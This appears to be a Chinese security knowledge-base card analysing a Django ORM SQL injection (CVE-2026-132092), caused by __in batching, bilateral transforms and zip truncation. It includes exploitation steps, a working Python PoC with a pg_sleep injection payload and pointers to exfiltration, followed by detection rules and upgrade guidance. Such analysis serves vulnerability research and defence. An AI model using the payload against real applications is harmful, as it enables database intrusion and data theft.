---
id: web-python-framework-django-in-split-bilateral-transform-alias-percent-sqli
title: Django __in 分片路径的占位符错位：bilateral transform 把 None 编成 LOWER(NULL)，zip 非 strict 丢掉 SQL 片段留下多余参数，含 %s 的别名吸收即注入（CVE-2026-132092）
type: scenario
domain: web
path: web/python/framework
technique: django-in-split-bilateral-none-alias-percent-sqli
tags:
- django
- python
- sqli
- orm
- in-lookup
- bilateral-transform
- zip-truncation
- placeholder
- psycopg
- clientcursor
- postgresql
- cve-2026-132092
cve:
- CVE-2026-132092
affected_versions: Django 6.1.x < 6.1.4、6.0.x < 6.0.11、5.2.x < 5.2.20（修复于 6.1.4 / 6.0.11 / 5.2.20；5.1.x/5.0.x/4.2.x 未评估，可能受影响）
severity: high
confidence: medium
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1548
  verified_at: '2026-12-25T19:13:53+08:00'
  notes: 已对照原文与全部图片核对；__in 分片 + bilateral transform + zip 非 strict 路径、报错与 6.1.4 补丁行为与原文截图一致；cve 与 affected_versions 保留。
url: /docs/web/python/framework/web-python-framework-django-in-split-bilateral-transform-alias-percent-sqli/
draft: false
kb_aliases:
- CVE-2026-132092 __in 分片
- Django in lookup 分片 SQL注入
- bilateral transform 注入
- zip strict 占位符错位
- LOWER(NULL) 参数错配
- split_parameter_list_as_sql 注入
- Django __in None 注入
---

## 一句话结论

CVE-2026-132092 的第二条注入路径：`__in` 的列表超过后端 `max_in_list_size()` 而进入 `split_parameter_list_as_sql()` 分片、且左值套了 `bilateral = True` 的自定义 transform 时，`None` 被编译成无参数的 `LOWER(NULL)`，使 `batch_process_rhs()` 产出的 SQL 片段数（3）与参数数（2）不一致；`FieldGetDbPrepValueIterableMixin.batch_process_rhs()` 里的 `zip(*pre_processed)` 没有 `strict`，配到两对就停，丢掉一个 `LOWER(%s)` 片段并把参数错配（`LOWER(NULL)` 挂上 `'beta'`），SQL 只剩一个占位符却有两个参数。查询里再有一个含 `%s` 的别名（如 `x%sy`）补上占位符后，psycopg3 `ClientCursor` 把第一个参数（攻击者的注入串）填进别名标识符，完成注入。

## 原理

- **分片入口**：`In.as_sql()`（6.1.3 lookups.py L551-581）：当 `self.rhs_is_direct_value()` 且 `max_in_list_size` 非空且 `len(self.rhs) > max_in_list_size` 时调用 `split_parameter_list_as_sql()`。PostgreSQL 的 `max_in_list_size()` 返回 `None`（不进分片）；Oracle 后端返回 1000。实验在 PostgreSQL 上用 `mock.patch.object(connection.ops, "max_in_list_size", return_value=2)` 让该分支生效。
- **普通 `__in` 会丢 `None`，分片路径不会**：普通路径的 `In.process_rhs()` 会把 `None` 从列表里丢掉（6.1.3 L531-536）；但 `split_parameter_list_as_sql()` 直接拿原始 `self.rhs` 调 `batch_process_rhs()`，`None` 留了下来。
- **bilateral transform 编译出无参片段**：`class BilateralLower(Lower): bilateral = True`，经 `register_lookup(CharField, BilateralLower)` 注册后用于 `filter(name__lower__in=[...])`。`In.batch_process_rhs()`（L61-76）的 bilateral 分支对每个 p 做 `Value(p, output_field=...)` → `apply_bilateral_transforms()` → `resolve_expression()` → `compiler.compile()`：`None` 编译为 `LOWER(NULL)`（无参数），`'beta'` 编译为 `LOWER(%s)`（参数 beta），`'gamma'` 编译为 `LOWER(%s)`（参数 gamma）。`sqls.append(sql)` 与 `sqls_params.extend(sql_params)` 分别追加 → `sqls` 3 个片段、`sqls_params` 只有 `('beta','gamma')` 两个。
- **`zip` 非 strict 截断**：`FieldGetDbPrepValueIterableMixin.batch_process_rhs()`（L344-357）里 `sql, params = zip(*(self.resolve_expression_parameter(compiler, connection, sql, param) for sql, param in zip(*pre_processed)))`。这里的 `zip(*pre_processed)` 没有 `strict=True`，按短的一侧（2 个参数）配对：`LOWER(NULL)` 配 `'beta'`、`LOWER(%s)` 配 `'gamma'`，第三个 `LOWER(%s)` 片段被丢掉。结果 SQL `IN (LOWER(NULL), LOWER(%s))` 只有 1 个占位符，参数却是 `('beta','gamma')` 两个 → psycopg 报 `ProgrammingError: the query has 1 placeholders but 2 parameters were passed`（`in_control` 复现，SQL `WHERE (LOWER("l_item"."name") IN (LOWER(NULL), LOWER(%s)))`，PARAMS `('beta','gamma')`）。
- **别名 `%s` 补位并按文本顺序拿到注入串**：加 `annotate(**{"x%sy": Lower("name")})` 后 SQL 变成 `... LOWER("l_item"."name") AS "x%sy" ... WHERE (LOWER("l_item"."name") IN (LOWER(NULL), LOWER(%s)))`。占位符 = 别名 1 + `LOWER(%s)` 1 = 2，参数 = `('p" , pg_sleep(2)::text AS "s', 'beta')` 2 个（`in_sleep`）：别名（文本在前）拿注入串，`LOWER(%s)` 拿 `'beta'`。
- **替换结果**：`COMPOSED` 为 `LOWER("l_item"."name") AS "x'p" , pg_sleep(2)::text AS "s'y" FROM "l_item" WHERE (LOWER("l_item"."name") IN (LOWER(NULL), LOWER('beta')))`；`WHERE` 命中 beta，耗时 2.00s。`"` 闭合 `"x'p"` 标识符、逗号引出 `pg_sleep(2)::text AS "s'y"` 新列，机理同 `__range` 路径的 ClientCursor 替换。
- **Oracle 为何不适用**：`oracle/operations.py quote_name()`（6.1.3 L384-395）在把标识符交给 `(query % args)` 前把 `%` 换成 `%%`（该阶段再还原成 `%`），所以别名里的 `%s` 在 Oracle 上不会成为绑定占位符。原文在 PostgreSQL 上 mock 进分片分支，复现的是 Django 侧的 `zip` 截断与参数错位，不是 Oracle 上的注入实测。
- **补丁**：6.1.4 / 6.0.11 / 5.2.20 把 `zip(*pre_processed)` 加了 `strict=True`，片段数与参数数不一致时在配对处抛 `ValueError`；`Range.get_rhs_op` 也改为 `start, end = rhs`。6.1.4 上 `in_control` / `in_sleep` 均报 `COMPILE ERROR: ValueError: zip() argument 2 is shorter than argument 1`，SQL 不会发到 PostgreSQL；回归测试 `test_values_expression_alias_bilateral_transform_null` 用 `assertRaises(ValueError)` 锁住该组合。

## 触发条件

- Django 受影响版本（6.1.x < 6.1.4、6.0.x < 6.0.11、5.2.x < 5.2.20）。
- PostgreSQL 后端 + psycopg3 `ClientCursor`（默认，未设 `OPTIONS["server_side_binding"]=True`）。
- 后端 `max_in_list_size()` 非 None 且列表长度超过该上限（Oracle 默认 1000 会进分片分支；PostgreSQL 返回 None，原文用 mock 改为 2 复现）。
- `__in` 左值使用 `bilateral = True` 的自定义 transform（如 `BilateralLower(Lower)`），列表含 `None`。
- 同一查询存在含 `%s` 的列别名（写死的 `annotate(**{"x%sy": ...})` 即可），且别名在 SQL 文本中位于 `__in` 占位符之前。

## 利用步骤

1. 确认版本/后端/psycopg3 默认 ClientCursor（同 range 卡）。
2. 确认存在经 `__in` 使用的 `bilateral=True` 自定义 transform，且后端 `max_in_list_size()` 非空；列表可含 `None` 且元素数超过上限。
3. 构造列表：`[None, PAYLOAD_SLEEP, 'beta']`（`PAYLOAD_SLEEP = 'p" , pg_sleep(2)::text AS "s'`）。
4. 查询加 `annotate(**{"x%sy": Lower("name")})`：`in_sleep` 返回 1 行 `['beta']`，耗时 2.00s；无别名的 `in_control` 在 6.1.3 报 `the query has 1 placeholders but 2 parameters were passed`。
5. 打补丁版本（6.1.4 / 6.0.11 / 5.2.20）在编译期抛 `ValueError: zip() argument 2 is shorter than argument 1`。
6. 数据外带同 range 卡：把 `PAYLOAD_SLEEP` 换成标量子查询 `CAST` 报错载荷，或用 `pg_sleep` 条件盲注。

## PoC

```python
# Django 6.1.3 + PostgreSQL + psycopg 3.3.10；先注册 bilateral transform
from django.db.models import CharField
from django.db.models.functions import Lower
from django.test.utils import register_lookup
from unittest import mock

class BilateralLower(Lower):
    bilateral = True

with register_lookup(CharField, BilateralLower), \
     mock.patch.object(connection.ops, "max_in_list_size", return_value=2):
    qs = (Item.objects.annotate(**{"x%sy": Lower("name")})
                    .filter(name__lower__in=[None, 'p" , pg_sleep(2)::text AS "s', 'beta']))
    # SQL: SELECT ..., LOWER("l_item"."name") AS "x%sy" FROM "l_item"
    #      WHERE (LOWER("l_item"."name") IN (LOWER(NULL), LOWER(%s)))
    # PARAMS: ('p" , pg_sleep(2)::text AS "s', 'beta')
    # COMPOSED: ... AS "x'p" , pg_sleep(2)::text AS "s'y" ... LOWER('beta')))  → ROWS 1 ['beta']，2.00s

# 无别名（in_control）：1 placeholder vs 2 params → ProgrammingError
#   the query has 1 placeholders but 2 parameters were passed
# 6.1.4 / 6.0.11 / 5.2.20：COMPILE ERROR ValueError: zip() argument 2 is shorter than argument 1
```

## 变体与关联

- 关联 [[web-python-framework-django-range-alias-percent-placeholder-sqli]]：CVE-2026-132092 主路径（`__range` 三值 + 别名/JSON key transform 的 `%s`），与本卡共享 ClientCursor 标识符替换段，但触发的是 `Range.get_rhs_op` 截断而非 `zip` 错位。
- 关联 [[web-generic-sqli-psycopg-clientcursor-quoted-identifier-placeholder]]：ClientCursor 在双引号标识符内替换 `%s` 的通用原语。
- 关联 [[web-python-framework-django-annotate-kwargs-alias-sqli]]、[[web-python-framework-django-jsonfield-keytransform-sqli-cve-2019-14234]]：其他 Django 别名/key transform SQL 注入，机制不同。
- 变体：不同 bilateral transform（`Upper`/自定义）与 `__in` 列表内容（多个 None 等）组合可能触发同类计数错位；`split_parameter_list_as_sql` 的 `sqls`/`sqls_params` 按 `max_in_list_size` 切片，不只是首段。
- 边界：PostgreSQL 默认 `max_in_list_size()` 为 None，此路径需要带上限的后端（Oracle）或像原文那样 mock/改配置；Oracle 的 `quote_name` 会把 `%` 转义成 `%%`，别名 `%s` 不成为占位符，原文未在 Oracle 实测注入；修复版本在 SQL 生成阶段抛 `ValueError`。

## 检测与防御

- **升级**：6.1.4 / 6.0.11 / 5.2.20 或以上（`zip strict=True` 与 `Range` 修复）；5.1.x/5.0.x/4.2.x 未评估。
- **代码**：`__in` 直接值列表不要混入 `None` 或超出后端上限的未校验列表；慎用 `bilateral=True` 自定义 transform 与动态别名；别名/key 用白名单，不拼用户输入。
- **静态排查**（原文 `detect_django_sqli.py`）：
  - R4：源码里存在 `bilateral = True` 的 transform 类，且后端 `max_in_list_size()` 非 None 时与 `__in` 分片组合 → 命中（样例 `views.py:8: [R4] bilateral transform BilateralLower can combine with __in batching`）；
  - R2：`annotate()`/`alias()`/`values()` 的别名字典键含 `%`；R3：`__range` 右值不是两元素字面量；R1 版本低于修复版本；R5 动态 key transform。
- **日志线索**：`the query has 1 placeholders but 2 parameters were passed`（`__in` 分片路径）；有 `%s` 别名时数量对齐、查询正常执行，日志不会出现该报错（原文提示：日志里出现这两条参数数量不匹配时说明附近有问题）。
- **权限**：以最小权限数据库角色运行应用，缩小注入可读对象范围。
